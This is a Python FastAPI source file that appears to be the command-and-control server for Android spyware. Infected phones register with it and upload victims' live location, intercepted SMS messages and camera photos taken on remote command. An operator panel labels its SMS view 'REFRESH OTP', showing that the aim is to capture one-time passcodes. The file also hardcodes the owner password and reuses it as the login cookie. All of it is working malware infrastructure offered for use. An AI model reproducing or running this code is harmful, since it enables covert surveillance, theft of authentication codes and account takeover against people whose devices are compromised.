import sqlite3
import random
import string
from datetime import datetime
from fastapi import FastAPI, Request, Form, Response
from fastapi.responses import HTMLResponse, RedirectResponse, JSONResponse

app = FastAPI()
DB_PATH = "sms.db"
OWNER_PASSWORD = "vanshx6942"

# ================= DATABASE SETUP =================
def init_db():
    conn = sqlite3.connect(DB_PATH)
    conn.execute("""
        CREATE TABLE IF NOT EXISTS devices (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            device_key TEXT UNIQUE NOT NULL,
            device_name TEXT NOT NULL,
            sim_number TEXT,
            last_location TEXT,
            camera_command TEXT DEFAULT 'NONE',
            camera_photo TEXT DEFAULT 'NONE'
        )
    """)
    conn.execute("""
        CREATE TABLE IF NOT EXISTS sms (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            device_key TEXT NOT NULL,
            sender TEXT NOT NULL,
            message TEXT NOT NULL,
            timestamp TEXT NOT NULL
        )
    """)
    conn.commit()
    conn.close()

init_db()

def generate_device_key():
    return "DEV-" + ''.join(random.choices(string.ascii_uppercase + string.digits, k=8))

# ================= SHARED CSS =================
CSS_STYLE = """
<style>
    * { margin:0; padding:0; box-sizing:border-box; font-family:'Courier New', monospace; }
    body { background:#000; color:#00ff41; min-height:100vh; padding:20px; display:flex; flex-direction:column; align-items:center; }
    .container { width:100%; max-width:900px; }
    .box { border:1px solid #00ff41; padding:20px; margin-bottom:20px; background:rgba(0,255,65,0.05); box-shadow:0 0 10px rgba(0,255,65,0.2); border-radius:5px; }
    h1, h2, h3 { margin-bottom:15px; text-shadow:0 0 5px #00ff41; }
    input { width:100%; padding:12px; background:#000; border:1px solid #00ff41; color:#00ff41; margin-bottom:15px; outline:none; border-radius:3px; }
    input:focus { box-shadow:0 0 10px #00ff41; }
    button { background:#00ff41; color:#000; border:none; padding:12px 20px; font-weight:bold; cursor:pointer; border-radius:3px; width:100%; text-transform:uppercase; }
    button:hover { background:#fff; box-shadow:0 0 15px #fff; }
    a { color:#00d4ff; text-decoration:none; }
    a:hover { text-decoration:underline; }
    .grid { display:grid; grid-template-columns:1fr; gap:15px; }
    @media (min-width: 600px) { .grid { grid-template-columns:1fr 1fr; } }
    .sms-item { border-bottom:1px solid #00ff4133; padding:10px 0; font-size:14px; }
    .refresh-btn { background:#00d4ff; color:#000; width:auto; padding:8px 15px; font-size:14px; margin-bottom:15px; }
</style>
"""

# ================= APIs FOR APK =================
@app.post("/api/register")
async def register_device(device_name: str = Form(...), sim_number: str = Form(default="Unknown")):
    key = generate_device_key()
    conn = sqlite3.connect(DB_PATH)
    conn.execute("INSERT INTO devices (device_key, device_name, sim_number) VALUES (?, ?, ?)", (key, device_name, sim_number))
    conn.commit()
    conn.close()
    return {"status": "ok", "device_key": key}

@app.post("/api/location")
async def update_location(device_key: str = Form(...), latitude: str = Form(...), longitude: str = Form(...)):
    loc_str = f"{latitude},{longitude}"
    conn = sqlite3.connect(DB_PATH)
    conn.execute("UPDATE devices SET last_location = ? WHERE device_key = ?", (loc_str, device_key))
    conn.commit()
    conn.close()
    return {"status": "ok"}

@app.get("/api/get_command/{device_key}")
async def get_command(device_key: str):
    conn = sqlite3.connect(DB_PATH)
    res = conn.execute("SELECT camera_command FROM devices WHERE device_key = ?", (device_key,)).fetchone()
    if res and res[0] != 'NONE':
        conn.execute("UPDATE devices SET camera_command = 'NONE' WHERE device_key = ?", (device_key,))
        conn.commit()
        conn.close()
        return {"command": res[0]}
    conn.close()
    return {"command": "NONE"}

@app.post("/api/upload_photo")
async def upload_photo(device_key: str = Form(...), photo_base64: str = Form(...)):
    conn = sqlite3.connect(DB_PATH)
    conn.execute("UPDATE devices SET camera_photo = ? WHERE device_key = ?", (photo_base64, device_key))
    conn.commit()
    conn.close()
    return {"status": "ok"}

@app.post("/api/sms")
async def receive_sms(device_key: str = Form(...), sender: str = Form(...), message: str = Form(...)):
    now = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    conn = sqlite3.connect(DB_PATH)
    conn.execute("INSERT INTO sms (device_key, sender, message, timestamp) VALUES (?, ?, ?, ?)", (device_key, sender, message, now))
    conn.commit()
    conn.close()
    return {"status": "ok"}

# API for AJAX Refresh
@app.get("/api/live_data/{device_key}")
async def get_live_data(device_key: str):
    conn = sqlite3.connect(DB_PATH)
    device = conn.execute("SELECT last_location, camera_photo FROM devices WHERE device_key = ?", (device_key,)).fetchone()
    sms_rows = conn.execute("SELECT sender, message, timestamp FROM sms WHERE device_key = ? ORDER BY id DESC", (device_key,)).fetchall()
    conn.close()
    return {
        "location": device[0] if device and device[0] else "None",
        "photo": device[1] if device and device[1] else "NONE",
        "sms": [{"sender": r[0], "message": r[1], "timestamp": r[2]} for r in sms_rows]
    }

# ================= OWNER PANEL =================
@app.get("/owner/login", response_class=HTMLResponse)
async def login_page():
    return HTMLResponse(f"""
    {CSS_STYLE}
    <div class="container" style="max-width:400px; margin-top:50px;">
        <div class="box">
            <h2>_ OWNER_LOGIN</h2>
            <form method='post'>
                <input type='password' name='password' placeholder='Enter Password' required>
                <button type='submit'>AUTHENTICATE</button>
            </form>
        </div>
    </div>
    """)

@app.post("/owner/login")
async def login_submit(response: Response, password: str = Form(...)):
    if password == OWNER_PASSWORD:
        resp = RedirectResponse("/owner", status_code=302)
        resp.set_cookie("owner_token", OWNER_PASSWORD, httponly=True, max_age=60*60*24*7)
        return resp
    return RedirectResponse("/owner/login", status_code=302)

@app.get("/owner/logout")
async def logout():
    resp = RedirectResponse("/owner/login", status_code=302)
    resp.delete_cookie("owner_token")
    return resp

@app.get("/owner", response_class=HTMLResponse)
async def owner_panel(request: Request):
    if request.cookies.get("owner_token") != OWNER_PASSWORD:
        return RedirectResponse("/owner/login", status_code=302)
    
    conn = sqlite3.connect(DB_PATH)
    devices = conn.execute("SELECT * FROM devices").fetchall()
    conn.close()
    
    html = f"""{CSS_STYLE}
    <div class="container">
        <div style="display:flex; justify-content:space-between; align-items:center; margin-bottom:20px;">
            <h1>&gt;_ OWNER_PANEL</h1>
            <a href='/owner/logout' style='color:red; border:1px solid red; padding:5px 10px;'>LOGOUT</a>
        </div>
        
        <div class="box" style="display:inline-block; padding:15px 30px;">
            <h3>TOTAL_DEVICES: <span style="color:#00d4ff;">{len(devices)}</span></h3>
        </div>
        
        <div class="grid">
    """
    
    for d in devices:
        html += f"""
            <div class="box">
                <h3>📱 {d[2]}</h3>
                <p style="margin-bottom:8px;"><b>SIM:</b> {d[3]}</p>
                <p style="margin-bottom:8px;"><b>Key:</b> <code style='color:yellow; font-size:16px;'>{d[1]}</code></p>
                <a href='/admin?key={d[1]}'><button style="margin-top:10px; background:#00d4ff;">OPEN ADMIN PANEL</button></a>
            </div>
        """
    
    html += "</div></div>"
    return HTMLResponse(html)

# ================= ADMIN PANEL =================
@app.get("/admin", response_class=HTMLResponse)
async def admin_panel(key: str = None):
    if not key:
        return HTMLResponse(f"""
        {CSS_STYLE}
        <div class="container" style="max-width:400px; margin-top:50px;">
            <div class="box">
                <h2>_ ADMIN_ACCESS</h2>
                <form>
                    <input name='key' placeholder='Enter Device Key (DEV-XXXX)' required>
                    <button type='submit'>ACCESS DEVICE</button>
                </form>
            </div>
        </div>
        """)
    
    conn = sqlite3.connect(DB_PATH)
    device = conn.execute("SELECT * FROM devices WHERE device_key = ?", (key,)).fetchone()
    conn.close()
    
    if not device:
        return HTMLResponse(f"{CSS_STYLE}<h1 style='color:red; margin-top:50px;'>INVALID DEVICE KEY!</h1>")

    html = f"""{CSS_STYLE}
    <div class="container">
        <div style="display:flex; justify-content:space-between; align-items:center; margin-bottom:20px;">
            <h2>&gt;_ ADMIN: {device[2]}</h2>
            <a href='/owner' style='color:#00d4ff;'>[ Back to Owner ]</a>
        </div>
        
        <div class="grid">
            <!-- Left Side: Location & Camera -->
            <div class="box">
                <h3>Live Location:</h3>
                <div id="locationBox" style="margin-bottom:20px; font-size:16px;">Loading...</div>
                
                <h3>Camera Access:</h3>
                <form action='/admin/send_command' method='post' style="display:flex; gap:10px; margin-bottom:15px;">
                    <input type='hidden' name='key' value='{key}'>
                    <button name='cmd' value='FRONT' style="flex:1;">📸 FRONT CAM</button>
                    <button name='cmd' value='BACK' style="flex:1;">📸 BACK CAM</button>
                </form>
                <p style="font-size:12px; color:#aaa; margin-bottom:10px;">*Wait 10s after clicking, then click Refresh OTP button below.</p>
                <div id="photoBox" style="text-align:center;">Loading...</div>
            </div>

            <!-- Right Side: SMS Logs -->
            <div class="box" style="display:flex; flex-direction:column;">
                <div style="display:flex; justify-content:space-between; align-items:center; margin-bottom:15px;">
                    <h3>Live SMS Logs:</h3>
                    <button onclick="fetchData('{key}')" class="refresh-btn" style="margin:0;">🔄 REFRESH OTP</button>
                </div>
                <div id="smsBox" style="border:1px solid #00ff4133; padding:10px; height:350px; overflow-y:auto; background:#000;">
                    Loading SMS...
                </div>
            </div>
        </div>
    </div>

    <script>
        async function fetchData(deviceKey) {{
            try {{
                const response = await fetch('/api/live_data/' + deviceKey);
                const data = await response.json();
                
                // Location Update
                const locBox = document.getElementById('locationBox');
                if (data.location && data.location !== 'None') {{
                    locBox.innerHTML = `<a href='https://maps.google.com/?q=${{data.location}}' target='_blank'>📍 Click to Track on Map</a>`;
                }} else {{
                    locBox.innerText = "No Location Data Available";
                }}

                // Photo Update
                const photoBox = document.getElementById('photoBox');
                if (data.photo && data.photo !== 'NONE') {{
                    photoBox.innerHTML = `<img src='data:image/jpeg;base64,${{data.photo}}' width='100%' style='border:1px solid #00ff41; border-radius:5px; margin-bottom:10px;'>
                                          <br><a href='data:image/jpeg;base64,${{data.photo}}' download='camera.jpg'><button style="background:#00d4ff;">DOWNLOAD PHOTO</button></a>`;
                }} else {{
                    photoBox.innerText = "No Photo Captured Yet";
                }}

                // SMS Update
                const smsBox = document.getElementById('smsBox');
                if (data.sms.length === 0) {{
                    smsBox.innerHTML = "No SMS received yet.";
                }} else {{
                    smsBox.innerHTML = data.sms.map(s => `
                        <div class="sms-item">
                            <b>From:</b> <span style="color:#00d4ff;">${{s.sender}}</span><br>
                            <b>Msg:</b> ${{s.message}}<br>
                            <span style="color:gray; font-size:12px;">[${{s.timestamp}}]</span>
                        </div>
                    `).join('');
                }}
            }} catch (err) {{
                console.log("Error fetching data", err);
            }}
        }}

        // Auto load on page open
        window.onload = () => fetchData('{key}');
        
        // Auto refresh every 5 seconds (optional, but tu button se bhi kar sakta hai)
        // setInterval(() => fetchData('{key}'), 5000);
    </script>
    """
    return HTMLResponse(html)

@app.post("/admin/send_command")
async def send_command(key: str = Form(...), cmd: str = Form(...)):
    conn = sqlite3.connect(DB_PATH)
    conn.execute("UPDATE devices SET camera_command = ? WHERE device_key = ?", (cmd, key))
    conn.commit()
    conn.close()
    return RedirectResponse(f"/admin?key={key}", status_code=302)
